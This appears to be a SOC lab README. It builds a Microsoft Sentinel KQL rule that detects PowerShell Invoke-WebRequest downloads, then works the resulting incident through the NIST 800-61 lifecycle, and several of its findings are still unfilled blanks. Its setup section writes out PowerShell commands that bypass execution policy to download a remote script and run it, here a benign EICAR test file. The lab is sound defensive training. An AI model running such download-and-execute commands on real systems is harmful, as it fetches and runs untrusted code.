# 🐚 PowerShell Suspicious Web Request Detection — Incident Response Scenario

**Tools Used:** Microsoft Sentinel · Microsoft Defender for Endpoint · Azure Virtual Machines · KQL · Log Analytics Workspace · MITRE ATT&CK Framework  
**Frameworks:** NIST 800-61 Incident Response Lifecycle  
**Skills Demonstrated:** Detection Engineering · PowerShell Threat Detection · Process Event Analysis · Incident Triage · Post-Exploitation Identification

---

## 📋 Overview

A common post-exploitation technique used by attackers is leveraging **legitimate system utilities like PowerShell** to download malicious payloads directly from the internet — blending in with normal system activity. This scenario detects when PowerShell uses `Invoke-WebRequest` to pull remote content, which is a hallmark of post-exploitation activity used to deploy malware, exfiltrate data, or establish command-and-control (C2) communication.

This lab walks through building a custom Sentinel detection rule, triggering an incident, and working it to closure following the **NIST 800-61 Incident Response Lifecycle**.

---

## 🔧 Pre-Lab Setup

- ✅ Azure Virtual Machine created and onboarded to **Microsoft Defender for Endpoint (MDE)**
- ✅ Logs confirmed flowing into Log Analytics Workspace from `DeviceProcessEvents`
- ✅ The following commands were run on the VM to simulate the attack:

```powershell
powershell.exe -ExecutionPolicy Bypass -Command Invoke-WebRequest -Uri 'https://raw.githubusercontent.com/joshmadakor1/lognpacific-public/refs/heads/main/cyber-range/entropy-gorilla/eicar.ps1' -OutFile 'C:\programdata\eicar.ps1';
powershell.exe -ExecutionPolicy Bypass -File 'C:\programdata\eicar.ps1';
```

> 📸 **Screenshot:** *Azure portal showing VM running + MDE device inventory confirmation*

---

## Part 1 — Creating the Detection Rule

### Objective
Build a **Scheduled Analytics Rule** in Microsoft Sentinel that fires when PowerShell uses `Invoke-WebRequest` to download content from the internet.

### KQL Detection Query

```kql
let TargetHostname = "windows-target-1"; // Replace with your VM name
DeviceProcessEvents
| where DeviceName == TargetHostname
| where FileName == "powershell.exe"
| where InitiatingProcessCommandLine contains "Invoke-WebRequest"
| order by TimeGenerated
```

> 📸 **Screenshot:** *KQL query results in Log Analytics showing PowerShell Invoke-WebRequest activity*

---

### Analytics Rule Configuration

Navigated to **Sentinel → Analytics → + Create → Scheduled Query Rule** and configured:

| Setting | Value |
|---|---|
| Rule Status | Enabled |
| MITRE ATT&CK Tactics | Execution (T1059.001) · Command & Control (T1105) |
| Run Query Every | 4 hours |
| Lookup Data For Last | 24 hours |
| Stop Rule After Alert | Yes (24 hours) |
| Alert Grouping | All alerts grouped into 1 incident per 24 hours |
| Incident Creation | Automatic |

**Entity Mappings:**

| Entity Type | Identifier | Value |
|---|---|---|
| Account | Name | AccountName |
| Host | HostName | DeviceName |
| Process | CommandLine | ProcessCommandLine |

> 📸 **Screenshot:** *Sentinel Analytics rule configuration — General tab*

> 📸 **Screenshot:** *Entity mapping configuration (Account, Host, Process)*

> 📸 **Screenshot:** *Completed rule visible in the Analytics rules list*

---

## Part 2 — Triggering the Alert

The detection rule was triggered by the PowerShell activity simulated during pre-lab setup. The `Invoke-WebRequest` command generated the necessary `DeviceProcessEvents` logs to satisfy the alert condition.

> 📸 **Screenshot:** *Sentinel Incidents panel showing the newly created PowerShell Web Request incident*

---

## Part 3 — Working the Incident (NIST 800-61 Lifecycle)

---

### 🔵 Phase 1: Preparation

- Roles, responsibilities, and runbooks were documented prior to the exercise
- Sentinel, MDE, and Log Analytics were confirmed operational
- Detection rules, entity mappings, and incident automation were validated

---

### 🟡 Phase 2: Detection & Analysis

**Step 1 — Validate and Assign**

- Incident confirmed as active in Sentinel → Threat Management → Incidents
- Incident assigned to self; status set to **Active**

> 📸 **Screenshot:** *Incident detail page showing status = Active, assigned owner*

**Step 2 — Investigate**

Launched the investigation graph via **Actions → Investigate** to visualize entity relationships across accounts, hosts, and processes.

**Findings from investigation:**
- Incident was triggered on __ different devices by __ different users
- PowerShell commands were used to download __ different scripts from the internet:
  - URL to Script 1
  - URL to Script 2

> 📸 **Screenshot:** *Sentinel Investigation graph showing Account, Host, and Process entity relationships*

**Step 3 — Verify Script Execution**

Cross-referenced downloaded scripts against process execution events to determine if any were subsequently run:

```kql
let TargetHostname = "windows-target-1"; // Replace with your VM name
let ScriptNames = dynamic(["eicar.ps1", "exfiltratedata.ps1", "portscan.ps1", "pwncrypt.ps1"]);
DeviceProcessEvents
| where DeviceName == TargetHostname
| where FileName == "powershell.exe"
| where ProcessCommandLine contains "-File" and ProcessCommandLine has_any (ScriptNames)
| order by TimeGenerated
| project TimeGenerated, AccountName, DeviceName, FileName, ProcessCommandLine
```

**Findings:** It was observed that after being downloaded, ___ and ___ scripts were subsequently executed by the ___ account.

> 📸 **Screenshot:** *KQL query results showing which scripts were executed post-download*

**User Context:** The affected user was contacted and stated they had recently installed free software around the time the events took place. This aligns with accidental malware delivery via bundled software.

---

### 🔴 Phase 3: Containment, Eradication & Recovery

**Containment**

- Machine was **isolated in MDE** to prevent further download or execution activity
- An **antimalware scan** was initiated within MDE on the isolated device

> 📸 **Screenshot:** *MDE device isolation confirmation screen*

> 📸 **Screenshot:** *MDE antimalware scan results*

**Eradication**

- Downloaded script files identified and flagged for removal
- Script analysis performed to understand behavior:
  - `eicar.ps1` — EICAR test file used to simulate malware detection (benign in lab context)
  - Additional scripts analyzed via ChatGPT for behavior summary

**Recovery**

- Device un-isolated after scan confirmed no persistent threats
- Systems restored to normal operational status

---

### 🟢 Phase 4: Post-Incident Activities

**Lessons Learned**

- Unrestricted PowerShell execution is a significant risk — `Invoke-WebRequest` is a common living-off-the-land technique
- A policy restricting PowerShell usage for standard users would reduce attack surface
- Script execution logging should be enabled to capture full command-line arguments

All findings, evidence, and recommendations were recorded directly in the Sentinel incident notes.

> 📸 **Screenshot:** *Sentinel incident notes/comments panel showing documented findings*

---

### ⚫ Phase 5: Closure

- All notes and evidence reviewed within the incident
- Incident confirmed fully investigated with no active threat remaining
- Incident closed in Sentinel as: **True Positive — Resolved**

> 📸 **Screenshot:** *Incident closed as True Positive in Sentinel*

---

## 🗂️ Summary

| Phase | Action Taken |
|---|---|
| Preparation | Sentinel + MDE environment validated; detection rule built and deployed |
| Detection | Alert fired on PowerShell Invoke-WebRequest activity |
| Analysis | Scripts downloaded identified; execution verified via KQL pivot |
| Containment | Device isolated in MDE; antimalware scan initiated |
| Eradication | Downloaded scripts analyzed and flagged for removal |
| Recovery | Device restored after clean scan |
| Post-Incident | PowerShell restriction policy proposed; findings documented |
| Closure | Incident closed as True Positive in Microsoft Sentinel |

---

## 📁 Repository Structure

```
01-PowerShell-Suspicious-Web-Request/
│
├── README.md                            ← This file
├── screenshots/
│   ├── 01-vm-mde-onboarding.png
│   ├── 02-kql-query-results.png
│   ├── 03-analytics-rule-general.png
│   ├── 04-entity-mapping.png
│   ├── 05-rule-in-analytics-list.png
│   ├── 06-incident-created.png
│   ├── 07-incident-active-assigned.png
│   ├── 08-investigation-graph.png
│   ├── 09-script-execution-query.png
│   ├── 10-mde-isolation.png
│   ├── 11-antimalware-scan.png
│   ├── 12-incident-notes.png
│   └── 13-incident-closed.png
└── queries/
    ├── powershell_web_request_detection.kql
    └── script_execution_verification.kql
```

---

*Part of the [Incident-Response-Sentinel](../README.md) repository — a collection of hands-on SOC labs following real-world detection and response workflows.*
